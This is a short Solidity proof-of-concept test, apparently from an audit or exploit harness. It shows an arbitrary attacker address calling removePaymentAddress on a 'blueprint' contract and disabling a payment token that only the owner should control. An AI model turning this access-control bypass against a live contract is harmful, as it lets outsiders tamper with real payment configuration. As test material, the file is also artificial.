// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin sets up a legitimate payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)));

        // Attacker attempts to remove the payment address.
        address attacker = address(0xA77AC4);
        vm.prank(attacker);
        bool ok = _bypass(
            "nonOwnerRemovePaymentAddress",
            address(blueprint),
            abi.encodeWithSignature("removePaymentAddress(address)", address(mockToken))
        );

        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.paymentAddressEnableMp(address(mockToken)), "token still enabled");
    }
}

